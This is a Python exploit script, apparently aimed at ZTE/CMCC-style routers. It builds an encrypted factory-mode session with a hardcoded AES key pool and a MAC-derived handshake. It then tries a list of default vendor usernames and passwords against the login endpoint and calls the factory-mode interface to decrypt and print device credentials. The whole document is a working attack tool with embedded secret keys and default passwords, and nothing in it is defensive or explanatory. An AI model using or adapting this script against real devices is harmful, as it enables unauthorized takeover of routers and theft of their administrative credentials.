import re, sys, time, urllib.request, urllib.error, http.client
sys.stdout.reconfigure(encoding="utf-8", errors="replace")
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

BASE = "http://192.168.1.1"
AES_KEY_POOL_NEW = bytes([
    0x8C,0x23,0x65,0xD1,0xFC,0x32,0x45,0x37,0x11,0x28,0x71,0x63,0x07,0x20,0x69,0x14,
    0x73,0xE7,0xD4,0x53,0x13,0x24,0x36,0xC2,0xB5,0xE1,0xFC,0xCF,0x8A,0x9A,0x41,0x89,
    0x3C,0x49,0xCF,0x5C,0x72,0x8C,0x9E,0xEB,0x75,0x0D,0x3F,0xD1,0xFE,0xCC,0x57,0x65,
    0x7A,0x35,0x21,0x3E,0x68,0x53,0x7E,0x97,0x02,0x48,0x74,0x71,0x95,0x34,0x53,0x84,
    0xB4,0xC3,0xE2,0xD6,0x27,0x3D,0xE6,0x5D,0x72,0x9C,0xBC,0x3D,0x03,0xFD,0x76,0xC1,
    0x9C,0x25,0xA8,0x92,0x47,0xE4,0x18,0x0F,0x24,0x3F,0x4F,0x67,0xEC,0x97,0xF4,0x99])
MOD, EXP = 0x9E9, 0x4F8 - 1
def _pad(b): return b + b"\x00" * (16 - len(b) % 16)
def ecb_encrypt(data, key): return Cipher(algorithms.AES(key), modes.ECB()).encryptor().update(_pad(data))
def ecb_decrypt(data, key):
    if len(data) % 16: data = _pad(data)
    return (Cipher(algorithms.AES(key), modes.ECB()).decryptor().update(data)).rstrip(b"\x00")
def key_pool_v2(r, new_r):
    idx = ((0x1000193 * r) & 0x3F ^ new_r) % 60
    return bytes((b ^ 0xA5) & 0xFF for b in AES_KEY_POOL_NEW[idx:idx+24])
def power(w):
    w %= MOD; acc = 1; e = EXP
    while e:
        if e & 1: acc = (acc * w) % MOD
        w = (w * w) % MOD; e >>= 1
    return acc & 0xFF
_REV = {}
for _v in range(MOD): _REV.setdefault(power(_v), _v)
def magic_bytes(mac):
    vals = [_REV[b] for b in mac] + [0]*6
    out = bytearray()
    for v in vals[:11]: out += bytes([v & 0xFF, (v >> 8) & 0xFF, 0, 0])
    out += bytes([vals[11] & 0xFF, (vals[11] >> 8) & 0xFF])
    return bytes(out)
def post(path, body):
    if isinstance(body, str): body = body.encode()
    req = urllib.request.Request(BASE + path, data=body)
    try:
        r = urllib.request.urlopen(req, timeout=8)
        return r.read(), r.status
    except urllib.error.HTTPError as e:
        return e.read(), e.code
    except (http.client.RemoteDisconnected, ConnectionError, OSError):
        return b"", 200

MAC = bytes.fromhex("001122334455")  # 改成你本机网卡 MAC
key = b""
def post_entry(plain): return post("/webFacEntry", ecb_encrypt(plain, key))

# 建会话
post("/", "")
post("/webFac", "SendSq.gch")
post("/webFac", "RequestFactoryMode.gch")
time.sleep(1)
r = int(time.time()) % 60
body, st = post("/webFac", "SendSq.gch?rand=%d\r\n" % r)
text = body.decode("utf-8", "replace")
new_r = int(re.search(r"newrand=(\d+)", text).group(1))
key = key_pool_v2(r, new_r)
print("session v2, newrand=%d key=%s" % (new_r, key.hex()))
body, st = post_entry(b"SendInfo.gch?info=12|" + magic_bytes(MAC))
print("sendInfo ->", st)

# v50 假门测试：垃圾凭据
body, st = post_entry(b"CheckLoginAuth.gch?&version50&user=zzzz&pass=yyyy")
print("v50 garbage zzzz/yyyy ->", st, body[:60])
body, st = post_entry(b"CheckLoginAuth.gch?&version50&user=factorymode&pass=nE%jA@5b")
print("v50 factorymode ->", st, body[:60])

USERS = ["factorymode", "CMCCAdmin", "user", "root", "admin", "telecomadmin", "cmcc", "mobile", "guest"]
PWS = ["nE%jA@5b", "aDm8H%MdA", "Zk2523Gb", "Zte521", "nE7jA%5m", "admin", "user",
       "cmcc", "Zk2523gb", "zk2523gb", "", "F6610M0", "cmccadmin", "password"]

hits = []
for u in USERS:
    for p in PWS:
        cmd = ("CheckLoginAuth.gch?&version61&user=%s&pass=%s" % (u, p)).encode()
        body, st = post_entry(cmd)
        if st == 200:
            hits.append((u, p))
            print("v61 HIT: %s/%s -> %d %r" % (u, p, st, body[:80]))
print("=== v61 hits:", hits)

# 对每个命中尝试 FactoryMode
for u, p in hits:
    post_entry(("CheckLoginAuth.gch?&version61&user=%s&pass=%s" % (u, p)).encode())
    for mode in (2, 1, 0):
        body, st = post_entry(("FactoryMode.gch?mode=%d&user=notused" % mode).encode())
        plain = ecb_decrypt(body, key).decode("utf-8", "replace") if body else ""
        print("FactoryMode after %s mode=%d -> %d len=%d %r" % (u, mode, st, len(body), plain[:150]))
        if plain:
            print(">>> CRED:", plain)
            break
